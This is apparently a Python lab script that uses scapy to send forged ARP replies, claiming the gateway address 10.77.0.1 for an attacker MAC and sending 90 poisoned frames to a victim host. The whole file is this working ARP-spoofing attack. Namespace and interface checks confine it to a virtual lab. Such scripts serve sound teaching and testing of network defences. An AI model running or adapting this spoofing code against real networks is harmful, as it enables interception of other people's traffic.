
import os
import time

from scapy.all import ARP, Ether, sendp, get_if_hwaddr

# Restrict this demonstration to the designated lab namespace.
lab_namespace = "/run/netns/arp-attacker"

if not os.path.exists(lab_namespace):
    raise SystemExit("Isolated lab namespace not found.")

if not os.path.samefile("/proc/self/ns/net", lab_namespace):
    raise SystemExit("Run only inside arp-attacker.")

interface = "lan0"

attacker_mac = "02:00:00:00:00:20"
victim_mac = "02:00:00:00:00:10"

if get_if_hwaddr(interface).lower() != attacker_mac:
    raise SystemExit("Incorrect lab interface.")

# A controlled false ARP claim for the fixed virtual lab.
frame = Ether(
    src=attacker_mac,
    dst=victim_mac
) / ARP(
    op=2,
    psrc="10.77.0.1",
    hwsrc=attacker_mac,
    pdst="10.77.0.10",
    hwdst=victim_mac
)

print("Starting isolated ARP experiment.")
print("Only synthetic lab traffic is being tested.")
print("Press Ctrl+C to stop.")

try:
    for count in range(90):
        sendp(frame, iface=interface, verbose=False)
        print(f"Lab test frame {count + 1}/90")
        time.sleep(1)

except KeyboardInterrupt:
    pass

finally:
    print("Lab experiment finished.")
